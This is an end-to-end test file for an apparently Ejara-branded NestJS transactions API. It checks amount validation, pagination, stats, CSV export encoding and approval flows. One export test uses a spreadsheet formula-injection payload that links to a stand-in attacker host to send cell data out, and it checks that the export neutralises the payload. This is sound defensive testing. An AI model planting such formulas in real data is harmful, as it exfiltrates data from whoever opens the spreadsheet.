import type { INestApplication } from '@nestjs/common';
import { Test, type TestingModule } from '@nestjs/testing';
import { DocumentBuilder, SwaggerModule } from '@nestjs/swagger';
import { TransactionStatus } from '@prisma/client';
import { randomUUID } from 'node:crypto';
import request from 'supertest';
import type { App } from 'supertest/types.js';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { AppModule } from '../src/app.module.js';
import { configureApp } from '../src/app.setup.js';
import { PrismaService } from '../src/prisma/prisma.service.js';
import {
  MAX_PAGE,
  MAX_PAGE_SIZE,
} from '../src/transactions/dto/list-transactions.query.js';

/**
 * End-to-end, over real HTTP, against the real database.
 *
 * ── WHY THIS LAYER EARNS ITS PLACE ────────────────────────────────────────
 * The service tests prove the lifecycle and the concurrency guarantee. What
 * they cannot see is everything between the socket and the service: the global
 * prefix, the validation pipe and its whitelist, the UUID pipe, the exception
 * filter's response shape, and the fact that a BigInt never reaches
 * `JSON.stringify`. Each of those is a real outage in its own right, and each
 * is invisible to a test that calls a method directly.
 *
 * `configureApp` is shared with main.ts precisely so this suite exercises the
 * same pipes and prefix the deployed process runs.
 */
describe('Transactions (e2e)', () => {
  let app: INestApplication<App>;
  let prisma: PrismaService;

  /** Tagged and tracked, so this suite cleans up only after itself. */
  const RUN_TAG = `e2e-${randomUUID()}`;
  const createdIds = new Set<string>();

  beforeAll(async () => {
    const moduleFixture: TestingModule = await Test.createTestingModule({
      imports: [AppModule],
    }).compile();

    app = moduleFixture.createNestApplication();
    configureApp(app);
    await app.init();

    prisma = app.get(PrismaService);
  });

  afterAll(async () => {
    if (createdIds.size > 0) {
      await prisma.transaction.deleteMany({
        where: { id: { in: [...createdIds] } },
      });
    }
    await app.close();
  });

  function api() {
    return request(app.getHttpServer());
  }

  async function createTransaction(
    body: Record<string, unknown> = {},
    headers: Record<string, string> = {},
  ) {
    const response = await api()
      .post('/api/transactions')
      .set(headers)
      .send({
        amountMinor: 250_000,
        currency: 'XAF',
        description: `${RUN_TAG} merchant payout`,
        ...body,
      })
      .expect(201);

    createdIds.add(response.body.id);
    return response.body;
  }

  // ───────────────────────────────────────────────────────── create ────────

  describe('POST /api/transactions', () => {
    it('creates a pending transaction and returns the full resource', async () => {
      const body = await createTransaction();

      expect(body).toMatchObject({
        status: TransactionStatus.PENDING,
        currency: 'XAF',
        /* A string over the wire. The assertion is on the type as much as the
           value: a regression to a JSON number would still equal 250000 here
           and would silently corrupt amounts above 2^53. */
        amountMinor: '250000',
      });
      expect(typeof body.amountMinor).toBe('string');
      expect(body.reference).toMatch(/^TXN-[A-Z0-9]{10}$/);
      expect(body.statusHistory).toHaveLength(1);
      expect(body.statusHistory[0].fromStatus).toBeNull();
    });

    it('rejects a client-supplied reference rather than ignoring it', async () => {
      /* `forbidNonWhitelisted` at work. A 201 that quietly dropped the field
         would teach the caller that it can choose references. */
      const response = await api()
        .post('/api/transactions')
        .send({ amountMinor: 100, reference: 'TXN-CHOSENBYME' })
        .expect(400);

      expect(response.body.message.join(' ')).toContain('reference');
    });

    it('rejects a client-supplied status', async () => {
      await api()
        .post('/api/transactions')
        .send({ amountMinor: 100, status: TransactionStatus.APPROVED })
        .expect(400);
    });

    /* ═══════════════════════════════════════════════════════════════════════
         THE ROUND TRIP. This is the test the amount contract exists for.
       ═══════════════════════════════════════════════════════════════════════
       Every response carries `amountMinor` as a decimal string, so a client
       must be able to send that same string back. These go over real HTTP, on
       purpose: the string has to survive `JSON.parse` on the way in and
       `JSON.stringify` on the way out, and only a request can prove that. The
       exhaustive list of rejected spellings lives in the DTO's own spec, which
       does not need a socket for each one. */
    it.each([
      ['an ordinary amount', '150000'],
      /* ── THE VALUE THAT CATCHES A `Number()` CONVERSION ──────────────────
         9007199254740993 is the first integer a double cannot hold, so if any
         layer on this path routes the string through a number, what comes back
         is 9007199254740992 and this fails. That is the entire reason the
         string form exists. */
      ['a value above 2^53', '9007199254740993'],
      /* The largest value the BIGINT column holds, which is also the largest
         this API accepts. If the bound and the column ever disagree, this is
         where it shows up. */
      ['the maximum of the amount column', '9223372036854775807'],
    ])(
      'accepts %s sent as a string and returns the identical string',
      async (_label, amountMinor) => {
        const created = await createTransaction({ amountMinor });
        expect(created.amountMinor).toBe(amountMinor);

        /* Read back through a different code path (the detail mapper after a
           fresh database read) rather than trusting the create response, which
           could in principle echo the request. */
        const fetched = await api()
          .get(`/api/transactions/${created.id}`)
          .expect(200);
        expect(fetched.body.amountMinor).toBe(amountMinor);
        expect(typeof fetched.body.amountMinor).toBe('string');

        /* And the list row, which is the third mapper call and the one a
           dashboard actually renders. */
        const listed = await api()
          .get('/api/transactions')
          .query({ search: created.reference })
          .expect(200);
        expect(listed.body.data[0].amountMinor).toBe(amountMinor);
      },
    );

    it('stores the string form as the full integer, not a rounded double', async () => {
      /* The response could be exact while the row was not, if something
         converted on the way in and back out symmetrically. Asking the
         database closes that off. */
      const created = await createTransaction({
        amountMinor: '9007199254740993',
      });

      const stored = await prisma.transaction.findUniqueOrThrow({
        where: { id: created.id },
      });
      expect(stored.amountMinor).toBe(9_007_199_254_740_993n);
    });

    it('treats the string and the number forms as the same amount', async () => {
      /* Both spellings of 150000 must produce one value, or clients using
         different HTTP libraries would disagree about what they created. */
      const [asString, asNumber] = await Promise.all([
        createTransaction({ amountMinor: '150000' }),
        createTransaction({ amountMinor: 150_000 }),
      ]);

      expect(asString.amountMinor).toBe(asNumber.amountMinor);
    });

    it.each([
      ['zero', 0, /greater than zero/],
      ['negative', -1, /greater than zero/],
      ['fractional', 15.5, /whole number/],
      /* A JSON number this large was rounded before the request arrived, so
         the value the caller meant is gone. Rejected, and told to use the
         string, rather than silently storing the wrong figure. */
      [
        'a number above the JSON-safe range',
        Number.MAX_SAFE_INTEGER + 2,
        /already been rounded/,
      ],
      ['an empty string', '', /must not be empty/],
      ['a padded string', ' 150000 ', /whitespace/],
      ['a negative string', '-5', /no sign/],
      ['a decimal string', '1.5', /no decimal separator/],
      ['exponent notation', '1e5', /exponent notation/],
      ['hexadecimal', '0x10', /Hexadecimal/],
      ['a string with leading zeroes', '0150000', /leading zeroes/],
      ['null', null, /JSON number/],
      [
        'one unit above the amount column',
        '9223372036854775808',
        /9223372036854775807/,
      ],
    ])(
      'rejects an amount that is %s, with one message that says why',
      async (_label, amountMinor, expected) => {
        const response = await api()
          .post('/api/transactions')
          .send({ amountMinor })
          .expect(400);

        /* One message, not three. The previous validator stack answered a
           string amount with three sentences, two of which were untrue. */
        expect(response.body.message).toHaveLength(1);
        expect(response.body.message[0]).toMatch(expected);
        /* Same envelope as every other error on this API. */
        expect(response.body).toMatchObject({
          statusCode: 400,
          error: 'Bad Request',
          path: '/api/transactions',
        });
      },
    );

    it('rejects a currency outside the allow-list, including the right code in lowercase', async () => {
      await api()
        .post('/api/transactions')
        .send({ amountMinor: 100, currency: 'ZZZ' })
        .expect(400);
      await api()
        .post('/api/transactions')
        .send({ amountMinor: 100, currency: 'xaf' })
        .expect(400);
    });

    it('defaults the currency when none is sent', async () => {
      const body = await createTransaction({ currency: undefined });
      expect(body.currency).toBe('XAF');
    });

    it('short-circuits a repeat create carrying the same Idempotency-Key', async () => {
      const key = randomUUID();
      const first = await createTransaction({}, { 'Idempotency-Key': key });
      const second = await createTransaction({}, { 'Idempotency-Key': key });

      expect(second.id).toBe(first.id);
    });

    it('rejects an oversized Idempotency-Key instead of truncating it', async () => {
      await api()
        .post('/api/transactions')
        .set('Idempotency-Key', 'k'.repeat(300))
        .send({ amountMinor: 100 })
        .expect(400);
    });
  });

  // ─────────────────────────────────────────────────────────── read ────────

  describe('GET /api/transactions', () => {
    it('returns the documented envelope, with string amounts inside the list', async () => {
      await createTransaction({ description: `${RUN_TAG} listed` });

      const response = await api()
        .get('/api/transactions')
        .query({ search: `${RUN_TAG} listed` })
        .expect(200);

      expect(Object.keys(response.body).sort()).toEqual(['data', 'meta']);
      expect(response.body.meta).toEqual({
        page: 1,
        pageSize: 20,
        total: 1,
        totalPages: 1,
      });
      /* The list path is a separate mapper call from the detail path, so the
         BigInt handling is asserted here too. This is exactly the spot where
         an interceptor-based fix tends to miss nested arrays. */
      expect(typeof response.body.data[0].amountMinor).toBe('string');
      expect(response.body.data[0].statusHistory).toBeUndefined();
    });

    it('refuses a page size above the hard cap', async () => {
      const response = await api()
        .get('/api/transactions')
        .query({ pageSize: 101 })
        .expect(400);

      expect(response.body.message.join(' ')).toContain('pageSize');
    });

    it('refuses an unknown query parameter and an unknown sort', async () => {
      await api()
        .get('/api/transactions')
        .query({ orderBy: 'amount' })
        .expect(400);
      await api()
        .get('/api/transactions')
        .query({ sort: 'currency:asc' })
        .expect(400);
    });

    /* ── THE FOUR PARAMETERS NOW ANSWER ONE REQUEST THE SAME WAY ──────────
       `?search=&status=&sort=&page=&pageSize=` is what a dashboard sends when
       every filter is cleared, and before BlankAsAbsent it was four different
       answers: `search` was ignored, `status` and `sort` were 400s, and `page`
       was a 400 claiming the page must not be less than 1, which is not what
       the request got wrong. */
    it('treats every empty query parameter as absent, not as an error', async () => {
      const response = await api()
        .get('/api/transactions')
        .query({ search: '', status: '', sort: '', page: '', pageSize: '' })
        .expect(200);

      /* The documented defaults, and `meta` states what was actually used, so
         nothing about the fallback is hidden from the caller. */
      expect(response.body.meta).toMatchObject({ page: 1, pageSize: 20 });
    });

    it('treats a whitespace-only search as absent rather than as a term', async () => {
      const [blank, missing] = await Promise.all([
        api().get('/api/transactions').query({ search: '   ' }).expect(200),
        api().get('/api/transactions').expect(200),
      ]);

      expect(blank.body.meta.total).toBe(missing.body.meta.total);
    });

    it('still refuses an out-of-range value, which is a different thing from an empty one', async () => {
      /* The point of BlankAsAbsent is not leniency. A value that is present
         and wrong is still a 400 on every field. */
      await api().get('/api/transactions').query({ page: 0 }).expect(400);
      await api().get('/api/transactions').query({ pageSize: 0 }).expect(400);
      await api().get('/api/transactions').query({ page: 'abc' }).expect(400);
      await api()
        .get('/api/transactions')
        .query({ status: 'pending' })
        .expect(400);
    });

    it('answers 400, not 500, for a page number whose offset no integer holds', async () => {
      /* ── THE SAME DEFECT CLASS AS THE AMOUNT BUG ────────────────────────
         `Number.isInteger(1e21)` is true, so the old `@Min(1)`-only `page`
         accepted it, multiplied it by the page size and handed the database an
         offset of 2e22. Prisma refused the argument and the caller was told
         the server had broken. A numeric input is only acceptable if it
         survives the arithmetic this service performs on it, which is exactly
         the rule the amount field enforces. */
      const response = await api()
        .get('/api/transactions')
        .query({ page: '1000000000000000000000' })
        .expect(400);

      expect(response.body.message.join(' ')).toContain('page cannot exceed');
    });

    it('accepts the largest page it documents, so the bound is not off by one', async () => {
      const response = await api()
        .get('/api/transactions')
        .query({ page: MAX_PAGE, pageSize: MAX_PAGE_SIZE })
        .expect(200);

      expect(response.body.data).toEqual([]);
      expect(response.body.meta.page).toBe(MAX_PAGE);
    });
  });

  describe('GET /api/transactions/stats', () => {
    it('resolves as a literal path and is not matched as an :id', async () => {
      /* ── THE ROUTE-ORDERING PROOF ───────────────────────────────────────
         `GET /transactions/stats` is declared above `GET /transactions/:id`
         in the controller. Were it below, Nest would match the parameterised
         route first, hand "stats" to the ParseUUIDPipe and answer 400 for a
         URL that is perfectly correct. A 200 here is the only way to know the
         ordering holds; reading the controller top to bottom is not, because
         nothing in the file stops someone moving the method. */
      const response = await api().get('/api/transactions/stats').expect(200);

      expect(Object.keys(response.body).sort()).toEqual([
        'countsByStatus',
        'oldestPendingCreatedAt',
        'pendingByCurrency',
      ]);
    });

    it('groups the pending value by currency, with string amounts, over real HTTP', async () => {
      const scope = `${RUN_TAG} stats-currencies`;
      await createTransaction({
        description: scope,
        currency: 'XAF',
        amountMinor: 1_200,
      });
      await createTransaction({
        description: scope,
        currency: 'EUR',
        amountMinor: 95,
      });

      const response = await api()
        .get('/api/transactions/stats')
        .query({ search: scope })
        .expect(200);

      /* Asserted through the HTTP layer as well as in the service suite,
         because this is where a BigInt that escaped the mapper would throw
         inside JSON.stringify and turn the endpoint into a 500. */
      expect(response.body.pendingByCurrency).toEqual([
        { currency: 'EUR', amountMinor: '95', count: 1 },
        { currency: 'XAF', amountMinor: '1200', count: 1 },
      ]);
      for (const entry of response.body.pendingByCurrency) {
        expect(typeof entry.amountMinor).toBe('string');
      }

      expect(response.body.countsByStatus).toEqual({
        PENDING: 2,
        APPROVED: 0,
        REJECTED: 0,
      });
      expect(response.body.oldestPendingCreatedAt).toMatch(
        /^\d{4}-\d{2}-\d{2}T/,
      );
    });

    it('answers with nulls and zeroes, not a 500, when nothing matches', async () => {
      const response = await api()
        .get('/api/transactions/stats')
        .query({ search: `${RUN_TAG} matches-nothing-at-all` })
        .expect(200);

      expect(response.body).toEqual({
        countsByStatus: { PENDING: 0, APPROVED: 0, REJECTED: 0 },
        pendingByCurrency: [],
        oldestPendingCreatedAt: null,
      });
    });

    it('reads an empty filter the same way the list endpoint does', async () => {
      /* The two endpoints share TransactionFiltersQuery, so they cannot drift
         on what `?status=` means. Asserted anyway, because the sharing is the
         kind of thing a later change undoes by redeclaring a field. */
      await api()
        .get('/api/transactions/stats')
        .query({ search: '', status: '' })
        .expect(200);
    });

    it('refuses pagination and sort parameters it does not implement', async () => {
      /* The stats query really has no `page` or `sort`, so the whitelist
         rejects them. Accepting and ignoring them would advertise behaviour
         the endpoint does not have. */
      await api().get('/api/transactions/stats').query({ page: 2 }).expect(400);
      await api()
        .get('/api/transactions/stats')
        .query({ sort: 'createdAt:asc' })
        .expect(400);
    });
  });

  // ───────────────────────────────────────────────────────── export ────────

  /**
   * ── WHAT ONLY A REAL REQUEST CAN PROVE ────────────────────────────────────
   * The service suite proves which rows are in the file and the mapper spec
   * proves what one line looks like. Neither can see the things that make this
   * endpoint usable: that `export` resolves as a literal path instead of being
   * handed to the ParseUUIDPipe, that the headers tell a browser to download
   * the file and tell a reviewer which filter produced it, that the byte-order
   * mark survives the socket, and that a `page` parameter is refused. Each of
   * those is a real defect that every test below the HTTP layer would miss.
   */
  describe('GET /api/transactions/export', () => {
    /** The data rows, with the BOM and the header line removed. */
    function dataLines(csv: string): string[] {
      return csv
        .split('\r\n')
        .slice(1)
        .filter((line) => line.length > 0);
    }

    it('resolves as a literal path and is not matched as an :id', async () => {
      /* ── THE SECOND ROUTE-ORDERING PROOF ────────────────────────────────
         `export` is the second literal sub-path on this controller, so it is
         the second chance for `GET :id` to shadow it. Declared below `:id`,
         Nest hands the word "export" to the ParseUUIDPipe and answers 400 for
         a URL that is perfectly correct. Reading the controller is not proof,
         because nothing in the file stops someone reordering the methods. */
      const response = await api().get('/api/transactions/export').expect(200);

      expect(response.headers['content-type']).toBe('text/csv; charset=utf-8');
    });

    it('sends headers that make it a download and say which filter produced it', async () => {
      const response = await api()
        .get('/api/transactions/export')
        .query({ status: TransactionStatus.PENDING, search: 'Douala payout' })
        .expect(200);

      /* The date and the filter are in the name because a reviewer ends a
         session with four of these in one Downloads folder, and
         `transactions(2).csv` is the one that gets attached to the wrong
         email. */
      expect(response.headers['content-disposition']).toMatch(
        /^attachment; filename="transactions-\d{4}-\d{2}-\d{2}-pending-search-douala-payout\.csv"$/,
      );
      /* The expected number of data rows, so a client can tell a complete
         download from one that was cut off: a truncated CSV is still valid
         CSV. */
      expect(Number(response.headers['x-transaction-count'])).toBe(
        dataLines(response.text).length,
      );
      /* A filtered extract of financial records, named after the filter, is
         exactly what a shared cache must not keep. */
      expect(response.headers['cache-control']).toBe('no-store');
    });

    it('leads with a byte-order mark and separates rows with CRLF', async () => {
      await createTransaction({ description: `${RUN_TAG} bom` });

      const response = await api()
        .get('/api/transactions/export')
        .query({ search: `${RUN_TAG} bom` })
        .expect(200);

      /* Excel on Windows reads a BOM-less UTF-8 CSV in the system code page,
         so every accented character in a francophone market comes out wrong.
         The charset in the Content-Type does not help: by the time Excel sees
         the file it is bytes on disk. */
      expect(response.text.charCodeAt(0)).toBe(0xfeff);
      expect(response.text).toContain('\r\n');
      expect(response.text.slice(1)).toMatch(/^id,reference,/);
    });

    it('keeps accented characters intact end to end', async () => {
      /* "Yaoundé" is an ordinary value here, not an edge case, and mojibake in
         the beneficiary column is the first thing a reviewer would report. */
      const description = `${RUN_TAG} Virement Yaoundé vers Ngaoundéré`;
      await createTransaction({ description });

      const response = await api()
        .get('/api/transactions/export')
        .query({ search: `${RUN_TAG} Virement` })
        .expect(200);

      expect(response.text).toContain('Yaoundé vers Ngaoundéré');
      expect(response.text).not.toContain('YaoundÃ©');
    });

    it('neutralises a description that arrived through the API beginning with =', async () => {
      /* ── THE VULNERABILITY, EXERCISED THE WAY AN ATTACKER WOULD ─────────
         Created over HTTP by a client that can only POST a transaction, then
         read back out of the export. This is the whole attack path: the
         attacker needs nothing but the create endpoint, and the victim is the
         reviewer who opens the file. */
      const payload = '=HYPERLINK("http://attacker.example/?d="&A1,"Click")';
      /* The payload is the WHOLE description, with no run tag in front of it:
         the guard fires on the first character of the field, so a tagged
         description would not be an attack and the test would prove nothing.
         Scoping is by the server-generated reference instead, which the search
         filter also matches. */
      const created = await createTransaction({ description: payload });

      const response = await api()
        .get('/api/transactions/export')
        .query({ search: created.reference })
        .expect(200);

      const [row] = dataLines(response.text);
      /* Quoted because the payload contains commas and quotes, and prefixed
         with the spreadsheet's text marker so nothing evaluates. */
      expect(row).toContain(`"'${payload.replaceAll('"', '""')}"`);
      /* And the formula is nowhere in the file as a cell of its own. */
      expect(response.text).not.toContain(',=HYPERLINK');
    });

    it('round-trips a description containing a comma, a quote and a newline', async () => {
      const description = `${RUN_TAG} Payout, "urgent"\nsecond line`;
      await createTransaction({ description });

      const response = await api()
        .get('/api/transactions/export')
        .query({ search: `${RUN_TAG} Payout` })
        .expect(200);

      /* The quoted field spans two physical lines, which is legal RFC 4180 and
         is exactly what a naive line-based writer breaks. The quote is doubled
         rather than backslash-escaped. */
      expect(response.text).toContain(
        `"${RUN_TAG} Payout, ""urgent""\nsecond line"`,
      );
      /* The row still has its full width: a mis-quoted comma would shift every
         column after the description, and the ISO timestamp is the last one. */
      expect(response.text).toMatch(
        /second line",\d{4}-\d{2}-\d{2}T[\d:.]+Z,\d{4}-\d{2}-\d{2} [\d:]+,\d{4}-\d{2}-\d{2}T[\d:.]+Z\r\n/,
      );
    });

    it('exports XAF with no decimal places and USD with two, from one request', async () => {
      /* The currency exponent, over HTTP, with both currencies in one file and
         one minor-unit integer. An export that divided everything by 100, or
         nothing, passes a single-currency test and fails this one. */
      const scope = `${RUN_TAG} csv-currencies`;
      await createTransaction({
        description: scope,
        currency: 'XAF',
        amountMinor: 150_000,
      });
      await createTransaction({
        description: scope,
        currency: 'USD',
        amountMinor: 150_000,
      });

      const response = await api()
        .get('/api/transactions/export')
        .query({ search: scope })
        .expect(200);

      expect(response.text).toContain(',XAF,150000,150000,');
      expect(response.text).toContain(',USD,150000,1500.00,');
    });

    it('carries an amount above Number.MAX_SAFE_INTEGER exactly', async () => {
      /* The string form of the amount goes in over HTTP and the exact integer
         has to come out the other side. Anything on this path that touched a
         double would answer 9223372036854775808. */
      const scope = `${RUN_TAG} csv-overflow`;
      await createTransaction({
        description: scope,
        currency: 'USD',
        amountMinor: '9223372036854775807',
      });

      const response = await api()
        .get('/api/transactions/export')
        .query({ search: scope })
        .expect(200);

      expect(response.text).toContain(
        ',USD,9223372036854775807,92233720368547758.07,',
      );
      expect(response.text).not.toContain('9223372036854775808');
    });

    it('exports exactly the set the list endpoint shows for the same query', async () => {
      /* The export's one promise, asserted across the HTTP layer where the
         query parsing also has to agree: the DTO is shared, so `?search=` and
         `?status=` cannot mean different things on the two endpoints. */
      const scope = `${RUN_TAG} csv-parity`;
      const approved = await createTransaction({ description: scope });
      await createTransaction({ description: scope });
      await api()
        .patch(`/api/transactions/${approved.id}/approve`)
        .send({})
        .expect(200);

      const [listed, exported] = await Promise.all([
        api()
          .get('/api/transactions')
          .query({ search: scope, status: TransactionStatus.PENDING })
          .expect(200),
        api()
          .get('/api/transactions/export')
          .query({ search: scope, status: TransactionStatus.PENDING })
          .expect(200),
      ]);

      const exportedIds = dataLines(exported.text).map(
        (line) => line.split(',')[0],
      );
      expect(exportedIds).toEqual(
        listed.body.data.map((row: { id: string }) => row.id),
      );
    });

    it('refuses pagination parameters rather than ignoring them', async () => {
      /* The export is the whole filtered set by definition, so `page=2` is a
         request this endpoint cannot honour. Accepting and ignoring it would
         hand the caller the whole file while it believed it had page two. */
      await api()
        .get('/api/transactions/export')
        .query({ page: 2 })
        .expect(400);
      await api()
        .get('/api/transactions/export')
        .query({ pageSize: 50 })
        .expect(400);
      /* And `sort`, for the same reason: the export's order is fixed at
         newest-first, which is the queue's default. */
      await api()
        .get('/api/transactions/export')
        .query({ sort: 'amountMinor:desc' })
        .expect(400);
    });

    it('reads empty and invalid filters exactly as the other two endpoints do', async () => {
      /* The shared DTO means an empty parameter is absent here too, and a
         present-but-wrong one is still a 400. Asserted because sharing is the
         kind of thing a later change undoes by redeclaring a field. */
      await api()
        .get('/api/transactions/export')
        .query({ search: '', status: '' })
        .expect(200);
      await api()
        .get('/api/transactions/export')
        .query({ status: 'pending' })
        .expect(400);
    });

    it('returns a header row and no data rows when nothing matches', async () => {
      const response = await api()
        .get('/api/transactions/export')
        .query({ search: `${RUN_TAG} matches-nothing-at-all` })
        .expect(200);

      /* A spreadsheet with columns and no rows, not an empty body: the
         reviewer who filtered too hard gets a file that says so. */
      expect(dataLines(response.text)).toEqual([]);
      expect(response.text.slice(1)).toMatch(/^id,reference,.*\r\n$/);
      expect(response.headers['x-transaction-count']).toBe('0');
    });
  });

  describe('GET /api/transactions/:id', () => {
    it('returns the transaction with its history oldest first', async () => {
      const created = await createTransaction();
      await api()
        .patch(`/api/transactions/${created.id}/approve`)
        .send({})
        .expect(200);

      const response = await api()
        .get(`/api/transactions/${created.id}`)
        .expect(200);

      expect(
        response.body.statusHistory.map(
          (entry: { toStatus: string }) => entry.toStatus,
        ),
      ).toEqual([TransactionStatus.PENDING, TransactionStatus.APPROVED]);
    });

    it('returns a list row plus statusHistory, and nothing else different', async () => {
      /* ── THE ONE DELIBERATE SHAPE DIFFERENCE, PINNED ────────────────────
         The detail response is documented as a list row plus its timeline, so
         a client has one transaction type with one optional field. This test
         is what keeps that true: a field added to one mapper and not the other
         fails here rather than being discovered by the frontend. */
      const created = await createTransaction({
        description: `${RUN_TAG} shape-parity`,
      });

      const [listed, detail] = await Promise.all([
        api()
          .get('/api/transactions')
          .query({ search: `${RUN_TAG} shape-parity` })
          .expect(200),
        api().get(`/api/transactions/${created.id}`).expect(200),
      ]);

      const row = listed.body.data[0];
      expect(Object.keys(detail.body).sort()).toEqual(
        [...Object.keys(row), 'statusHistory'].sort(),
      );
      /* Not just the same keys: the same values, field by field. */
      const { statusHistory, ...withoutHistory } = detail.body;
      expect(withoutHistory).toEqual(row);
      expect(statusHistory).toHaveLength(1);
    });

    it('answers 400 for a malformed id, not 500', async () => {
      /* Without the ParseUUIDPipe this reaches Postgres, which rejects the
         cast, and Prisma surfaces it as an unknown error: a 500 for what is
         plainly a bad request. */
      const response = await api()
        .get('/api/transactions/not-a-uuid')
        .expect(400);

      expect(response.body).toMatchObject({
        statusCode: 400,
        error: 'Bad Request',
      });
      expect(response.body.path).toBe('/api/transactions/not-a-uuid');
      expect(response.body.timestamp).toMatch(/^\d{4}-\d{2}-\d{2}T/);
    });

    it('answers 404 for an id that is well-formed but unknown', async () => {
      const response = await api()
        .get(`/api/transactions/${randomUUID()}`)
        .expect(404);

      expect(response.body).toMatchObject({
        statusCode: 404,
        error: 'Not Found',
      });
    });
  });

  // ──────────────────────────────────────────────────── the approve flow ────

  describe('PATCH /api/transactions/:id/approve', () => {
    it('approves a pending transaction and records the reason', async () => {
      const created = await createTransaction();

      const response = await api()
        .patch(`/api/transactions/${created.id}/approve`)
        .send({ reason: 'Beneficiary verified against payout history' })
        .expect(200);

      expect(response.body.status).toBe(TransactionStatus.APPROVED);
      /* Terminal, so the UI has nothing left to offer. */
      expect(response.body.allowedTransitions).toEqual([]);
      expect(response.body.statusHistory).toHaveLength(2);
      expect(response.body.statusHistory[1]).toMatchObject({
        fromStatus: TransactionStatus.PENDING,
        toStatus: TransactionStatus.APPROVED,
        reason: 'Beneficiary verified against payout history',
      });
      expect(typeof response.body.amountMinor).toBe('string');
    });

    it('works with no body at all, because the reason is optional', async () => {
      const created = await createTransaction();

      await api().patch(`/api/transactions/${created.id}/approve`).expect(200);
    });

    it('answers 409, with the lifecycle explanation, on a second approval', async () => {
      const created = await createTransaction();
      await api()
        .patch(`/api/transactions/${created.id}/approve`)
        .send({})
        .expect(200);

      const response = await api()
        .patch(`/api/transactions/${created.id}/approve`)
        .send({})
        .expect(409);

      expect(response.body).toMatchObject({
        statusCode: 409,
        error: 'Conflict',
        message: 'Transaction is already approved.',
      });
    });

    it('answers 409 when rejecting an already approved transaction', async () => {
      const created = await createTransaction();
      await api()
        .patch(`/api/transactions/${created.id}/approve`)
        .send({})
        .expect(200);

      const response = await api()
        .patch(`/api/transactions/${created.id}/reject`)
        .send({ reason: 'changed my mind' })
        .expect(409);

      expect(response.body.message).toMatch(/can no longer be changed/);
    });

    it('answers 404 for an unknown id', async () => {
      await api()
        .patch(`/api/transactions/${randomUUID()}/approve`)
        .send({})
        .expect(404);
    });

    it('rejects an over-long reason', async () => {
      const created = await createTransaction();

      await api()
        .patch(`/api/transactions/${created.id}/approve`)
        .send({ reason: 'x'.repeat(501) })
        .expect(400);
    });
  });

  describe('PATCH /api/transactions/:id/reject', () => {
    it('rejects a pending transaction', async () => {
      const created = await createTransaction();

      const response = await api()
        .patch(`/api/transactions/${created.id}/reject`)
        .send({ reason: 'Sanctions screening returned a possible match' })
        .expect(200);

      expect(response.body.status).toBe(TransactionStatus.REJECTED);
    });
  });

  // ───────────────────────────────────────────────────────── health ────────

  describe('GET /health', () => {
    it('is served outside the /api prefix and confirms the database', async () => {
      const response = await api().get('/health').expect(200);

      expect(response.body).toMatchObject({ status: 'ok', database: 'up' });
    });

    it('is not also served under /api, so there is one probe URL and not two', async () => {
      await api().get('/api/health').expect(404);
    });
  });

  // ──────────────────────────────────────────────────────── the contract ────

  describe('the OpenAPI document', () => {
    /* ── WHY THIS IS A TEST AND NOT A MANUAL CHECK ──────────────────────────
       `SwaggerModule.createDocument` is the one line in main.ts that the rest
       of this suite cannot reach, because the testing module does not run
       main.ts, and it is a line that throws on a malformed @ApiProperty. The
       failure mode without this test is a service whose tests are green and
       whose process will not boot. Asserting on the paths also means a route
       added without documentation fails here. */
    it('describes every route, and documents the amount as a string', () => {
      const document = SwaggerModule.createDocument(
        app,
        new DocumentBuilder()
          .setTitle('Ejara Transactions API')
          .setVersion('1.0')
          .build(),
      );

      expect(Object.keys(document.paths).sort()).toEqual([
        '/api/transactions',
        '/api/transactions/export',
        '/api/transactions/stats',
        '/api/transactions/{id}',
        '/api/transactions/{id}/approve',
        '/api/transactions/{id}/reject',
        '/health',
      ]);

      /* The decision that a client generator must see. A schema saying
         `type: number` here would produce clients that silently round
         amounts. */
      const amount = document.components?.schemas?.TransactionResponseDto;
      expect(amount).toMatchObject({
        properties: { amountMinor: { type: 'string' } },
      });

      /* The same decision on the aggregate, where it matters more: a generated
         client that read this as a number would round a pending total that
         every row inside it carried safely. */
      expect(document.components?.schemas?.PendingByCurrencyDto).toMatchObject({
        properties: { amountMinor: { type: 'string' } },
      });

      /* ── THE REQUEST SIDE OF THE SAME DECISION ──────────────────────────
         The create schema has to advertise BOTH accepted forms, or a generated
         client is built against whichever one the document happened to name
         and the other is discovered in production. A `type: 'number'` here
         would also tell every client generator that the string a response
         carries cannot be sent back, which is the bug this contract fixes. */
      const createSchema = document.components?.schemas?.CreateTransactionDto;
      expect(createSchema).toMatchObject({
        properties: {
          amountMinor: {
            oneOf: [
              { type: 'string', pattern: '^[1-9][0-9]*$' },
              { type: 'integer', minimum: 1 },
            ],
          },
        },
      });
    });
  });
});
